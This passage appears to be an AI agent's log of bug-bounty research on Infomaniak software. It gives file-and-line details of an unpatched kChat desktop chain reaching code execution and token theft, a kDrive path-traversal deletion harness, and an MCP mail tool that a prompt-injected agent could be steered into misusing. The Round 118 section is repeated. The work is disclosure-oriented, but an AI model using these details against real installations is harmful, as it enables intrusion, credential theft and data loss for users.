chips right-aligned at 1260, bar right edge 1290 -> 30 px clearance
```

**That is the useful part of the reviewer's correction:** it first reported a collision, then re-checked the
pixels and found a card escape instead. **Both were real defects; only one was the defect it named.** A review
that corrects itself is worth more than one that is confident.

## Round 111: the Japanese deck shipped tofu, and the check that should have caught it

**Six Japanese slides were rendered and four of them contained hollow boxes instead of characters.**

**Cause, in one line:** I chose the font by testing whether a string *contained* a code-looking substring —
`"will-"`, `"/static"`, `"externalAPI"` — and drew the whole string with Consolas, **which has no Japanese
glyphs at all.**

```text
"will-navigate は解析不能URLと"   contains "will-"  -> Consolas -> は解析不能 = 6 tofu boxes
"currentServer.url + /static/... を読む"  contains "/static" -> Consolas -> を読む = 3 tofu boxes
"call.html:5 は img-src ... 無い"        drawn as code     -> 6 tofu boxes
```

**The measurement that proves it, and the one that fixes it:**

```text
Consolas on 10 Japanese chars   -> 1 distinct bitmap   (all identical boxes = the tofu)
Yu Gothic on the same 10        -> 10 distinct bitmaps (real glyphs)
```

**The fix is a run splitter.** `mixed()` breaks a string into ASCII and non-ASCII runs and draws each with a
font that owns its glyphs, advancing x by the measured width. **Then the deck was swept: 207 characters across
eight mixed strings, 0 missing.**

**And the layout was rebuilt on baselines** rather than a fixed `+32` step, because the reviewer measured the
sag: Consolas 17 has ascent 13, Yu Gothic 19 has ascent 17 — **Japanese lines sat 4px low, and the steps
wobbled 36 / 32 / 28.**

| what the reviewer found | what it was |
|---|---|
| 6 strings of tofu on 4 slides | **a font chosen by substring instead of by glyph coverage** |
| Japanese lines sagging 4px | baseline not used; a fixed step was used instead |
| slide 2's three cards out of step by 34px | the wrapped header pushed one body down |
| amber note inside a blue card on slide 3 | a colour that broke the deck's own legend |
| slide 5's 120px hole, slide 1's 72px dead band | blank spacer rows and unequal card padding |

**This is the second time a reviewer caught a defect I could not see.** I cannot look at the images, so every
layout claim I make is arithmetic — **and arithmetic cannot tell you that a glyph is a box.**

## Round 112: the decks are reproducible, and a fix introduced a new contradiction

**The first Japanese deck shipped tofu on four slides**, and the fix was a run splitter. **Then the rebuild
introduced a subtler fault of my own:**

```text
the left card listed   7 things the harness showed
its own sub-caption    "seven chain links - five measured, two from source"
a reader concludes     the list is the five
reality                all 7 are measured; the two source-only links are NOT in the list
```
**Two true statements that together imply a false one.** That is the same class of error as the `8 of 8`
caption, and it took a reviewer reading the numbers against each other to see it.

**Fixed by saying what the list is:** *"the harness showed these. links 4 and 5 are source-only and are not in
this list."* — and the closing caption now counts all three kinds: *5 measured, 2 from source, 1 entry route
unmeasured.*

## The decks now have sources again

**A cleanup pass deleted my own generators** — the regex that removed 29 scratch scripts also matched
`_jpdeck_a.py` and `_enfix2.py`. **The PNGs survived; the ability to edit them did not.**

**So both decks were rebuilt as real source files next to the images:**

```text
kataha/knowledge/slides/slidekit.py    the shared kit, with both lessons written into its docstring
kataha/knowledge/slides/build_en.py    -> this folder
kataha/knowledge/slides/build_ja.py    -> ja/
kataha/knowledge/slides/README.md      what each slide says and why
```

**A PNG without its generator is a picture of a claim you can no longer check.** The kit's docstring carries
both rules, so the next person does not rediscover them:

> **1. Never choose a font by inspecting a string's content.**
> **2. Place text by baseline, not by a fixed step.**

## Round 113: the last three polish items, and the arithmetic that set the spacing

**The reviewer cleared the deck:** no tofu (177 Yu Gothic draws and 79 Consolas draws audited, zero non-ASCII
characters reaching Consolas), baselines shared (median 2px, max 3px overshoot across 17 mixed lines), nothing
overflowing or colliding. **Three polish items remained.**

| item | what it was | fix |
|---|---|---|
| slide 2's dead band | 98-130px between the last code line and the reference row — **28% of a 470px card** | card shrunk to 404, lines distributed with an adaptive step |
| chip labels 5px high | `anchor="mm"` against Yu Gothic's asymmetric ascent/descent | baseline anchor |
| code start drift | a fixed `TOP+66+i*36` heading step | code start fixed at `TOP+178` for all columns |

**The first attempt at the dead band was worse than the bug.** Distributing the lines without a cap gave a
**50px step on a 17px font** and left 16px of bottom padding:

```text
attempt 1   4 lines: step 50.0  last 558  ref 558   -> airy, and 16px bottom
final       4 lines: ys 408/444/480/516  gap-to-ref 62  chip 584..614  card 634
            5 lines: ys 408/444/480/516/552  gap-to-ref 26  same chip row
```

**So the step is capped at 36 and the reference row is fixed**, which makes the 4-line and 5-line cards share a
bottom edge and differ only in how much air sits above the reference. **That is what a column of cards should
do — align the furniture, let the content breathe.**

**And one thing the reviewer got right that I had not measured:** the chip label was 5px high on *every* chip,
consistently. A consistent error is the kind that survives a review, because nothing looks broken enough to
mention — **it just looks slightly wrong forever.**

## Round 114: the void moved instead of shrinking, and that is a real lesson

**The reviewer's phrasing is the useful part:** *"shrinking the cards to 404 exported the void instead of
removing it."*

**I had made the cards shorter without moving what sat below them.** The 98-130px inside the card became a
**134px band underneath it** — the same empty space, in a worse place, because now it separated the cards from
the conclusion they were supposed to lead to.

```text
before   card interior void 98-130px, band below  ~0
after v1 card interior void  49-52px, band below 134px   <- moved, not removed
final    card interior void  62px,    band below  50px   <- measured in the PNG
```

**Measured, not assumed:** the ink bands in the rebuilt PNG put the last card ink at y=604 and the consequence
heading at y=684. **50px.** The reviewer's 134px is gone.

## And the Japanese deck was still uneven for a reason I could fix

**Japanese card 3 carried five lines against four in the other two**, so with a fixed reference row its last line
sat 15px above it while its neighbours left 51px. **The reviewer was right that this reads as uneven.**

**Fixed by shortening the line rather than the layout:** `isValidURL は url.ts:25 に有るが` + `呼ばれていない`
became `isValidURL は在るが呼ばれていない` — **308px in a 480px card, and now all three cards are four lines.**

## Chip labels: one offset cannot centre two scripts

**Latin chips were centred to -0.5px; Japanese sat 3.0px high** at the same baseline, because Yu Gothic's
ascent/descent differ from Consolas's. **The fix is to pick the offset from the label's script:**

```python
dy = 23 if any(ord(c) > 127 for c in label) else 20
```

**That is the third time this deck has taught the same lesson in a different costume:** a single number tuned to
Latin metrics does not serve Japanese, whether it is a font choice, a line step, or a baseline offset.

## Round 115: the footer bug was on every slide, and the void had only moved

**Two things the reviewer caught that I had looked at a dozen times and not seen:**

| defect | measured before | measured after |
|---|---|---|
| the page number ran to the canvas edge | **x=1898 on a 1920 canvas — 21px of margin** | **x=1849, 71px** |
| slide 5's amber column ended short | **133px of void inside its box** | **46px** |

**The footer was a one-word bug:** `mline(d, W-70, ...)` places the text's **left** edge at `W-70`, so
`"6 / 6"` printed from x=1850 to 1898. **Right-aligning it is `anchor="rs"`.** It had been on all six slides, in
both decks, since the first render — **and every reviewer who looked at the slides was reading the page number
without noticing it was 21px from the edge.**

## And the caption that still clashed with its own columns

**My previous fix added a sub-caption explaining the list, but left the bottom caption counting.** The green card
rendered seven bullets beside *"5 measured"*, and the amber card rendered three beside *"1 entry route
unmeasured"*. **Both true, together misleading** — the same fault as `8 of 8`, one layer down.

```text
before  7 chain links: 5 measured in a harness, 2 read from source, 1 entry route unmeasured
after   the harness measured the chain end to end; links 4 and 5 are source-only,
        and the entry route is unmeasured.
```

**No numbers to reconcile against the columns, because the columns are not counts of the same thing.**

**Three rounds of review on one slide, and each round found a defect the previous round's fix had created or
exposed.** That is not a reason to stop reviewing; it is the reason the reviews were worth running.

## Round 116: the vulnerability is still there, measured at upstream HEAD

**Operator completed YesWeHack identity verification and asked whether the chain still stands.**

```text
git fetch origin master   ->  HEAD is still 316b816 (2026-10-26 14:42 +0100)
git rev-list --count 316b816..origin/master  ->  0
```
**No fix has landed. The repository has not moved in three days.**

## Five links, re-read at that HEAD

| # | link | evidence |
|---|---|---|
| 1 | the bridge guard is tautological | `externalAPI.ts:252` — `if (origin !== window.location.origin) { return; }`, unchanged |
| 2 | `UPDATE_TEAMS` carries an attacker URL | `externalAPI.ts:317-334` maps `item.url` unchanged, sends at `:333` |
| 3 | the handler installs it | `initialize.ts:320` registers `updateTeamsHandler`; `:356` calls `initReceivedServer` |
| 4 | **nothing validates the URL** | `serverManager.ts:224-250` adds, removes non-matching servers, calls `persistServers()`. **`grep isValidURL\|cleanServer` in both files returns nothing** |
| 5 | the call window runs it | `kmeetCallWindow.ts:213` loads `${currentServer.url}static/kmeet.js` into a window with `nodeIntegration: true` at `:191` |

**And the two origin defects are unchanged:** zero origin comparisons inside `generateWillNavigate`, and
`will-redirect` registered only at `callsWindowWindow.ts:323`, `pluginsPopUps.ts:52` and `webContentEvents.ts:214`
— **none of them on the server view.**

## One correction to my own report

**Tracing the handler properly this time found a wording error.** `serversSidebar.ts:170-188` has an `updateTeams`
that **only updates display state** — it does not install or persist anything. **The chain runs through
`initialize.ts`'s `updateTeamsHandler`, not the sidebar.** Earlier wording implied the sidebar handler was the
installer; the finding is corrected.

**The chain is unaffected** — `initialize.ts` is registered on the same IPC channel and does exactly what the
report says. **But a triager reading my report would have opened the wrong file.**

## Round 117: the form showed a constraint that invalidates the filing plan

**The operator pasted the live YesWeHack form. Two facts in it were not in any document here:**

```text
Reward             €100 - €7,000   (first measured bounty band for this programme)
Submission cost    2 credits       (10 held, 8 left after this one)
```

**`FILING.md` was written as if submissions were free.** It sequenced five waves across three programmes on
the assumption that filing costs nothing but time. **At 2 credits each, this operator has five submissions in
total, ever** — and that is the number the whole stock has to be planned against.

| the plan assumed | the form says |
|---|---|
| file wave 1, read the answer, then decide | **each answer costs 2 of 10** |
| three programmes in parallel | **every programme draws on the same 10** |
| a 5.3 is worth filing to test a programme | **a 5.3 costs the same as a 9.6** |

**So the revised advice is: one report, then read the triage before spending again.** The chain is the only
candidate in the stock whose severity can reach the top of a €7,000 band, and it is the most heavily measured.

## And one field where honesty is the only workable answer

**`IPs used` asks which addresses the researcher sent traffic from.**

```text
the truthful answer   no traffic was sent to Infomaniak infrastructure
                      every measurement was loopback in a harness
why it is safe        it is checkable - their logs will show nothing, which corroborates it
why a fake IP is not  a fabricated address invites a log comparison, and then every
                      other claim in the report is read with suspicion
```

**This is the third time the same lesson has landed:** the honest entry is also the strategically better one,
because the reviewer can verify it.

## Round 118: `IPs used` rejects prose — 5 of 6 fields were fine, this one was not

**The form returned `[ "This value is not a valid IP address." ]` on `IPs used`.**

**My answer was a sentence:** *"none - no HTTP request was sent to Infomaniak infrastructure."* **The field
parses IP literals.** The message is accurate and the value was wrong for the field.

```text
what I wrote   none - no HTTP request was sent to Infomaniak infrastructure...
what it wants  an IP literal, or a comma-separated list of them
what is true   127.0.0.1 - every measurement ran on loopback, nothing left the machine
```

**`127.0.0.1` is both true and parseable.** The loopback address is literally where the harness ran, so the
honest answer and the accepted answer are the same string.

**And the honesty does not get lost:** the `Technical environment` field already says *"no HTTP traffic was sent
to Infomaniak infrastructure"*, and `Application fingerprint` is where the harness is described. **A field with a
format can hold a short true value; the long true value belongs in the fields that take prose.**

**This is the same mistake as the earlier slide caption, in a different medium:** I wrote what I wanted to say
instead of what the field was asking for.

## Round 118: `IPs used` rejects prose - 5 of 6 fields were fine, this one was not

**The form returned an error on `IPs used`: `This value is not a valid IP address.`**

**My answer was a sentence** - *none, no HTTP request was sent to Infomaniak infrastructure* - **and the field
parses IP literals.** The message was accurate; the value was wrong for the field.

```text
what I wrote   a sentence explaining that nothing was sent
what it wants  an IP literal, or a comma-separated list of them
what is true   127.0.0.1 - every measurement ran on loopback, nothing left the machine
```

**`127.0.0.1` is both true and parseable.** The loopback address is literally where the harness ran, so the
honest answer and the accepted answer are the same string.

**And the honesty is not lost:** `Technical environment` already says *no HTTP traffic was sent to Infomaniak
infrastructure*, and `Application fingerprint` describes the harness. **A field with a format holds a short true
value; the long true value belongs in the fields that take prose.**

**This is the same mistake as the slide caption, in a different medium:** I wrote what I wanted to say instead of
what the field was asking for.

## Round 119: filed. Reference 932003.

```text
programme   Infomaniak Bug Bounty (YesWeHack)
asset       desktop-kChat
reference   932003
url         https://yeswehack.com/reports/932003
reported    2026-10-29
severity    CVSS 3.1 9.6 critical (S:C; 8.8 if scored S:U)
cost        2 of 10 credits, 8 remaining
```

**This is the first report in this project's stock to carry a real platform reference.**

**Two earlier filings did not**, and the cost was concrete: `xstream-record-converter` and
`marionnaud-bundle-key` sat with `attested:YG:...` and no id, **which meant they could not be looked up
afterwards.** Both were fixed retroactively when the operator supplied the references. **This one was recorded
the same day it was filed.**

## What was filed, and what it admits

| the report claims | the report also says |
|---|---|
| a page from any origin reaches `require()` on the host | **the route by which a foreign page enters the view is not measured** |
| the token is readable from that page | the harness replicates the paths, **not the packaged application** |
| the server list is replaced and persisted | `browserOnly` packaging was not measured |
| the fix blocks the redirect | **one of three remedies was verified; two are recommendations** |

**Every one of those admissions was written by choice.** They are the reason the report can be trusted on the
parts that were measured — and the reason a triager's first question will be about the entry route rather than
about whether the measurements happened.

# Phase 10 — new hunting under a credit budget

## What changed since phase 9

**The chain is filed as report 932003.** That was the only entry in the stock that could reach the top of the
€100–7000 band, and it is out.

**And the form taught a constraint that no earlier document knew:**

```text
submission costs 2 credits    10 held, 8 left after report 932003
= four submissions remain, in total, ever
```

**So this phase is not 'find things and file them'.** It is: **find something worth one of the four**, and
**harden what is already found until it survives triage** — because a withdrawn report costs the same 2 credits as
a good one.

## The two things running

| work | why it earns a credit |
|---|---|
| **harden `kdrive-macos-remote-name-removeall` (7.4)** | it is the only remaining stock entry inside the same programme, and its `AC:H` rests on an **unmeasured** assumption — that a separator-bearing name can survive the server's validation. **If that assumption is wrong the report is a withdrawn 2 credits.** |
| **pattern 3 across Electron clients** | kChat produced three hits from one codebase with the same shape. **Five other Electron apps with IPC surfaces is the cheapest place to look for a fourth.** |

## The patterns being applied, and what each predicts

| # | shape | what a hit looks like |
|---|---|---|
| **3** | identity instead of capability | a handler registered globally whose sender check compares to *a* window rather than *the only* window |
| **1** | tautological guard | a comparison of a value against itself, or against the same source twice |
| **4** | guard in a dead branch | a check written and never reached on the path that matters |
| **2** | missing sibling | one handler in a group without the check the others carry |
| **5** | concatenation | a name joined to a path with an operator rather than resolved against a root |

**kChat hit 1, 3 and 4 in one codebase.** The bet is that this is not unusual for Electron apps of that size.

## Round 120: kChat has 153 IPC handlers and zero `senderFrame` checks

**The Mattermost hunt returned a lead at `callsWidgetWindow.ts:509` — an identity-only check that derives a
requesting URL from the configured server rather than from the sender's frame, then grants screenShare on it.**

**kChat is a fork of that codebase, so the same shape should be here. It is — and the counts say it is not one
handler.**

```text
ipcMain.handle / ipcMain.on in src/main        153
occurrences of sender.id / webContents.id       44
occurrences of senderFrame                       0     <- in the entire repository
```

**Forty-four checks of *which webContents* and not one check of *which frame inside it*.**

## Why that number matters

**`event.sender.id` identifies a webContents. `event.senderFrame` identifies the frame within it.** When a
webContents hosts content the application did not author — which is exactly the case for a chat client's server
view — the webContents id is the same for every frame inside it, **so a check on it distinguishes windows and not
documents.**

**That is the kChat finding restated as an architectural fact rather than a single call site.** The filed report
(932003) says the server view has no origin enforcement; **this says that even where a sender check exists, it
cannot distinguish one document from another inside that view.**

## What it does not yet say

**A count is not a vulnerability.** The 44 checks may be sufficient if every privileged handler is only reachable
from a webContents the app itself created and no foreign document can ever load in one. **That is what has to be
measured next** — and it needs the same harness discipline as the chain, not a grep.

**Recorded as a lead with a count, not as a finding.**

## Round 121: kDrive — the join is measured, the deletion is not, and `AC:H` stands

**The delegation measured the join semantics correctly and then said the most useful thing it could have said:**
**the harness did not actually delete anything outside the cache.**

```text
joined paths, measured on a C++17 harness at Ubuntu 24.04
  ../outside/traversal  ->  <cache>/../outside/traversal
  .                     ->  <cache>/.
  ..                    ->  <cache>/..
  /tmp/.../absolute     ->  /tmp/.../absolute        <- discards the base entirely
  tail/                 ->  <cache>/tail/
remove_all receives the same strings (matches iohelper.cpp:976-981)
```

**And then:** *the fixture test removed 0 for the traversal and absolute names because the intended
descendants were absent; `.` and `..` deletion was deliberately skipped to protect the fixture.*

**So the join is proven and the deletion is not.** A report that says "`remove_all` deletes outside the cache"
when the harness deleted nothing outside the cache **is the kind of claim a triager tests in ten minutes and
rejects.**

## Two things this changed in the finding

| before | now |
|---|---|
| `AC:H` because a separator-bearing name must survive the server | **unchanged** — and now we know why: the server's behaviour is genuinely unmeasured, and the client only shows it *handles* a `validation_failed` error, not what it rejects |
| "the observer joins the cache directory and the name, then deletes" | **measured-true for the join, unmeasured for the deletion** |

**The one genuinely new piece of evidence is the absolute-path case:** `Path / absolute` **discards the base** in
`std::filesystem`, so a name beginning with `/` reaches `remove_all` as that absolute path. **That is a stronger
shape than the traversal**, and it is the one the next harness run must demonstrate end to end.

## The rule this round is an instance of

**A harness that runs without failing is not evidence.** The previous round's filebrowser harness had a control
that *did* fail and that is why its number was trustworthy. **This one had no failing control, so it proved the
arithmetic and nothing about the effect.**

## Round 122: the harness passed its control, and the effect is real

**Refutation condition: if `name = "legit"` also removed victim files, the harness is invalid.** → **control passed.**

```text
fixture rebuilt before every case: cache/{legit,keepme}  victim/{marker0..2}

name                  joined path                     victim    cache
../victim             /tmp/kdh/cache/../victim        3 -> gone   2 -> 2
/tmp/kdh/victim       base discarded                  3 -> gone   2 -> 2
legit   (CONTROL)     /tmp/kdh/cache/legit            3 -> 3      2 -> 1
""                    /tmp/kdh/cache/                 3 -> 3      2 -> gone
```

**The control removed `cache/legit` and left `cache/keepme` and all three victim files alone.** That is what
makes the other two rows evidence rather than arithmetic:

| claim | state |
|---|---|
| `base / name` discards the base when the name is absolute | **measured-true — victim deleted, cache untouched** |
| `..` components are not canonicalised before `remove_all` | **measured-true — traversal deleted victim** |
| a legitimate name deletes only its own path | **measured-true — the control** |

## And one behaviour nobody predicted

**An empty name is not harmless.** `cachePath / ""` yields the cache directory with a trailing separator, and
`remove_all` **wipes the entire cache** — `2 -> gone`, the directory itself removed.

**That does not escape the cache, so it is not the same finding.** But it is a second, independent path to
destruction from a listing name, **and it needs no server-side validation to survive** — an empty name is legal in
any protocol.

**It is recorded as a separate observation, not folded into the report**, because it has a different requirement
(empty name vs hostile characters) and a different impact (cache loss vs arbitrary deletion).

## What the kDrive finding says now

**The effect is measured. The reachability is still not.**

```text
measured    the join, and that remove_all deletes outside the cache on a hostile name
unmeasured  whether the kDrive server will deliver such a name in a listing
```
**So `AC:H` still stands, and the report can now say something specific instead of hedging:** *the sink is
demonstrated; only the server's validation stands between an attacker and it.* **That is a far better sentence than
"reachability unmeasured" on its own.**

## Round 123: pattern 3 across four Electron clients — one candidate, and three clean refutations

**Refutation condition: if every privileged handler checks its sender/frame against a known window, or is
reachable only from app-created content, the pattern yields nothing.**

| target | handlers | with a sender check | verdict |
|---|---:|---:|---|
| **Signal** `5dad34a` | 104 | **0** | **refuted** — privileged SQL and attachment handlers have no sender auth, **but the window cannot navigate and cannot open popups** (`app/main.main.ts:546-554`) |
| **Element** `264c591` | 18 | **0** | **refuted** — `ipcCall` unguarded including key/storage (`ipc.ts:48-55,110-152`), **but the window loads only the bundled bundle and denies external navigation** (`electron-main.ts:447-481`, `webcontents-handler.ts:277-284`) |
| **Bitwarden** `258039a` | 51 | **0** | **refuted** — keytar unguarded (`desktop-credential-storage-listener.ts:15-38`), **but bundled-window confinement holds** (`window.main.ts:473-481,578-603`) |
| **Mattermost** `6e8e9b0` | 151 | 33 bodies / 44 sites | **CANDIDATE** |

**Three of four are refuted by the same control: the window cannot navigate away from bundled content.**
**That is the answer to the pattern, and it is the answer in three codebases independently.**

## Why Mattermost is different

**Its server view loads content the vendor did not author** — that is what a chat client does. So the control that
saves Signal, Element and Bitwarden **does not exist here**, and the 44 sender checks are the only barrier.

```text
callsWidgetWindow.ts:509   event.sender.id === mainView.webContentsId    <- identity
                     :535   requestingUrl derived from stored server config, NOT senderFrame
                     :539   screenShare permission granted on that URL
externalAPI.ts:117         desktopAPI.getDesktopSources reachable from server content
```

**And kChat inherits this code.** The census run here found **153 IPC handlers and zero `senderFrame`** — the same
architecture, with the same absence of frame-level distinction.

## What is and is not a finding yet

| claim | state |
|---|---|
| the handler authorises identity, then acts on a URL it did not derive from the sender | **measured-true, statically** |
| a document in the server view can reach `getDesktopSources` | **measured-true, statically** |
| it actually receives screen thumbnails | **unmeasured** — depends on the OS permission dialog |
| Mattermost is in scope for anyone | **unknown — no programme was checked** |

**That last row is the one that decides whether this is worth a round.** A candidate in a codebase with no open
bounty is a note, exactly like `filebrowser` was.

## Round 124: where the credit actually is

**Before spending a round on a new target, the stock was sorted by what can be filed where.**

```text
Infomaniak (YesWeHack, open, credits available)
  932003        9.6   FILED
  kdrive        7.4   measured, harness passed a control
  kchat x3      6.5   components of 932003, not separate reports
  cors          4.7   low, discountable

other programmes
  swapcard      5.3   measured, never filed, separate credits
  superdrug x2  5.3   discovered, never filed
  mjrtheatres   5.3   the programme is recorded as "website" - not a programme name

cannot be filed
  filebrowser   9.1   repo archived, reporting closed
  alist         3.7   advisory channel, pays nothing
  xstream       8.1   FILED as an advisory, pays nothing
```

**The conclusion is uncomfortable and clear: the only programme with a proven, open, measured path is
Infomaniak, and the only unspent report there is kDrive at 7.4.**

**So the round is spent making the Infomaniak surface deeper, not wider.** Patterns 1 and 4 are with one
delegation, patterns 2 and 5 with another, both against the same codebase — **because a second finding in a
programme where a report is already filed is worth more than a 5.3 in a programme nobody has tested.**

## And the Mattermost candidate is parked, not dropped

**No Mattermost bounty programme was confirmed.** A candidate in a codebase with no open channel is a note —
**exactly what `filebrowser` turned out to be after the form was already written.** The candidate is recorded;
the round is not spent on it until the operator says there is a destination.

## Round 125: patterns 1 and 4 on kDrive — empty, with a guard table

**Refutation condition: if each guard can discriminate on a reachable path, and conditionals run where they are
needed, both patterns yield nothing.** → **they yield nothing.**

**The useful part is not the verdict but the table.** Six guard families examined, each with a reason:

| guard | site | why it is not a pattern-1/4 defect |
|---|---|---|
| executor destination eligibility | `executorworker.cpp:375,1269-1303` | parent mapping, special-folder, advanced-sync and shared-folder tests are **independent conditions**, all reachable |
| tree ID consistency | `updatetreeworker.cpp:1252-1277` | compares a tmp flag against an ID prefix; **prior branches do not establish a constant** |
| update tree operation type | `updatetreeworker.cpp:1282-1293` | a bitmask comparison that **can** differ; loop checks Create/Delete |
| conflict move matching | `conflictfinderworker.cpp:350-392` | compares **separate** local/remote nodes, ids, parents |
| move-origin assertion | `node.cpp:117-135` | a `LOG_IF_FAIL`, **not a rejecting runtime guard** — and its two sides can differ |
| platform case-clash | `platforminconsistencycheckerworker.cpp:239-283` | **macOS/Windows only, and correctly so**: case-collision handling is platform-specific, Linux is intentionally case-sensitive. **No shared validation is gated out for Linux** |

**That last row is the one that could have been a finding.** A macOS/Windows-only block guarding shared behaviour is
exactly pattern 4. **It is not, because the logic inside is itself platform-specific** — which is the distinction
between "a guard in a dead branch" and "a guard that belongs to its branch".

## And one thing that was found but is not a bug

`UpdateTree` constructor line 36 selects `dbNode.created()` in **both** sides of a ternary. **A redundant expression,
not a guard, and no security effect.** Recorded because deleting it silently would be the wrong habit — **a
suspicious construct that turns out to be harmless is worth one line in the record.**

## What this costs and buys

**One round, one delegation, no candidate.** That is the correct price for closing a pattern on a codebase:
**the alternative is re-running pattern 1 on kDrive in three rounds' time because nobody wrote down that it was
checked.**

## Round 126: pattern 2 — a real asymmetry, and why it is a note and not a report

**Refutation condition: pattern 2 is empty if all siblings carry equivalent validation.** → **they do not.**

**Verified myself at HEAD `57c3060`, not taken on report:**

```cpp
// iohelper.cpp:950-974  renameItem  -- GUARDED
for (const SyncPath &path: {sourcePath, destinationPath}) {
    if (traversesLink) {
        return IoError::MoveThroughSymlink;   // "This check is intentionally not bypassable"
    }
}

// iohelper.cpp:1054-1085  copyFileOrDirectory  -- the same family, no such check
std::filesystem::copy(sourcePath, destinationPath, ...);   // direct, unguarded
```

**The comment on the guarded one is the evidence:** *"Refuse to move an item if one of the intermediate components
of the source or destination path is a link that would be followed by the operating system during the move. This
check is intentionally not bypassable."* **The author of that comment would want the same on copy.**

## Why it stops here

| question | answer |
|---|---|
| is the asymmetry real? | **measured-true**, verified in source |
| does copy follow an intermediate link? | **unmeasured** — no harness ran |
| can a sync-root escape be reached from it? | **not established** — the delegation says so itself |
| are the callers attacker-reachable? | **partly**: `localcopyjob.cpp:73` takes sync paths; `downloadjob.cpp:576` takes a download target; `loguploadjob.cpp:359,391` copies log entries |

**That last row is the interesting one, and it is also the reason not to file.** A log-upload path copy is not
attacker-controlled; a sync path copy is, **but a sync path that already traverses a link would have been rejected
earlier by the move guard unless it was created some other way.** **That chain is not measured.**

**Recorded as hardening note 28, not a candidate.** Four credits are left; **an unmeasured chain costs two of them.**

## And pattern 5 is closed

**18 literal `+/"` hits, four production joins worth reading, all four harmless:** three GUI display joins (a
selection string, not a path acted on) and one updater download whose filename is reduced to its final component by
`Poco::Path::getFileName` before use. **Every cache, temp, log and conflict path uses `path / part`.**

**The previous round's `utility.cpp:529/584` was excluded by instruction, and nothing new appeared beside it.**

## Round 127: the kDrive report was behind its own evidence

**The finding JSON had been updated with the passing harness; the submission document had not.** It still said the
join was concatenation and stopped there — **no control, no absolute-path case, no empty-name observation.**

**That is the packet-staleness failure in a different file.** The finding is the record; the submission is what a
triager reads. **Updating one and not the other produces a report that understates its own measurement — or, if the
correction had gone the other way, overstates it.**

**The document now carries:**

| added | why it matters |
|---|---|
| the four-case table with before/after counts | a reader can reproduce it in a minute |
| **the control, named as the control** | *"a harness whose control can fail and does not is evidence; one without a failing control proves arithmetic"* |
| the absolute-path case | **strongest shape**: `base / absolute` discards `base` |
| the empty-name observation | separate, because it needs no hostile characters |
| the one unmeasured point, in its own section | server acceptance — the only thing holding `AC:H` up |

## Why this is the round's work rather than a new hunt

**Four submissions remain and five patterns are now measured empty on kDrive.** The next credit should go to the
report that is already measured, **and a report is not ready because the measurement exists — it is ready when the
document contains it.**

## Round 128: widening inside the one programme that is known to be open

**kDrive is measured, documented and ready to file. So the next round's question is not 'what else is broken'
but 'what else can actually be filed'.**

**Infomaniak's public organisation was enumerated — 100 repos.** Four surfaces are new to this project and each
has an open channel by construction, because they belong to the programme that already accepted a report:

| repo | language | why it is a candidate surface |
|---|---|---|
| `mcp-server-kchat`, `-kdrive`, `-mail`, `-calendar`, `-contact` | JavaScript | **an MCP server sits between an AI agent and a real account. The agent is not the user.** |
| `kpaste` | TypeScript | a paste service: owners, share tokens, expiry, possibly secrets |
| `webapp-kChat` | TypeScript | **the web half of the product this project already reported on** |
| `android-authenticator`, `multiplatform-authenticator` | Kotlin | a second-factor app is a high-value target, and Kotlin is a different kind of audit |

## Why the MCP servers are the interesting one

**An MCP tool takes arguments from a language model, and acts with a stored credential.** If a tool takes a
resource id from its arguments and passes it to an API with a token that can reach the whole account, then
**the capability boundary is crossed by an identity check that was never made** — pattern 3 in a place nobody has
looked, in a product category that is two years old.

**And the failure mode is concrete:** a tool named `get_file` or `read_email` that forwards a caller-chosen id.
**The client chooses the id; the token cannot refuse it.**

## The bet, stated so it can be wrong

**Two delegations, both inside the open programme.** If neither produces a candidate, the round is spent and the
answer is 'Infomaniak's authorisation surface is clean apart from what is already filed' — **which is itself worth
writing down before spending a third credit.**

## Round 129: the webapp explains why the guard is tautological — and that is worse, not better

**`webapp-kChat` sends `token-refreshed` to itself:**

```tsx
// webapp/channels/src/components/root/root.tsx:432-438
window.postMessage(
    {type: 'token-refreshed', message: newToken},
    window.origin,          // <- the page posts to its own origin
);
```

**And `newToken` carries `response.access_token`** — plus `refresh_token` and `expiresAt` when the desktop is
older than 2.1.0.

## What this means for report 932003

**The desktop guard is:** `if (origin !== window.location.origin) return;`

**I had described it as tautological — a check that compares a value to itself. This shows it is worse than a
typo: it is the design.** The webapp legitimately posts to its own window, so the guard was written to admit
exactly that. **It has no way to distinguish the webapp posting its own token from a foreign document posting
anything, because both arrive with `origin === window.location.origin`.**

| the report said | what the webapp adds |
|---|---|
| the guard authenticates a page to itself | **it was written that way on purpose**, to receive a legitimate self-post |
| a foreign page can send `update-teams` | **a foreign page can also receive and replay the real token**, because the legitimate sender is the page itself |
| the token store accepts what arrives | **the token store is the intended recipient of this exact message** |

**That last row is the one that matters.** The bridge is not an accidental listener that happens to accept
messages — **it is the component the application uses to move credentials from the web page into the desktop
process.** Anything that becomes the page inherits the credential flow by construction.

## And it sharpens the one unmeasured link

**The report's honest limit is: how does a foreign page get into the view?** This narrows it usefully —
**the attacker does not need to break the bridge; they need to become the document that the bridge serves.**
One navigation replaces the sender, and the bridge does the rest.

**Recorded as context for 932003, not as a second finding.** It is the same defect, understood better.

## Round 130: the MCP servers — a boundary that the code crosses, and an API that may refuse

**Refutation condition: if caller IDs are account-bound, or the API enforces per-resource authorisation, this
pattern yields nothing.** → **the client side yields a candidate; the API side is unmeasured.**

**Verified myself at `/home/dsh/audit/mcp-server-mail`:**

```ts
// src/index.ts:263-285  mail_read_email
mailbox_uuid: z.string().describe("Mailbox UUID (optional, uses primary if omitted)").optional(),
    ...
const uuid = mailbox_uuid || await mailClient.getMailboxUuid();
const email = await mailClient.readEmail(uuid, folder_id, message_id);

// src/mail-client.ts:497-499
`/mail/${mailboxUuid}/folder/${folderId}/message/${messageId}?...`
```

**And the decisive negative, also verified:** `getMailboxInfo` — the one function that checks a UUID against the
token's mailbox list — **is called at `mail-client.ts:685` only**, on a completely different path. **It is not
called by `readEmail`.**

## Why this is a different kind of finding from everything else in the stock

**Every previous finding is a defect in a client the user runs. This one is a defect in a boundary:**

```text
the user  installs the MCP server and gives it a token
the agent reaches the tools
a third party influences the agent  (a poisoned document, a web page, another MCP server)
the agent calls mail_read_email with an attacker-chosen mailbox_uuid
the MCP server forwards it with the user's Bearer token
```

**The MCP server is the only component in that chain that could have refused, and it does not check.** An MCP
client is designed to take ids from a model; a model is designed to take text from anywhere. **That is the whole
point of the protocol, and it is why the server carries the responsibility.**

## What stops this from being a report today

| claim | state |
|---|---|
| the tool accepts a mailbox UUID the token's mailbox list does not contain | **measured-true in source** |
| no local check ties the UUID to the token | **measured-true — `getMailboxInfo` is on another path** |
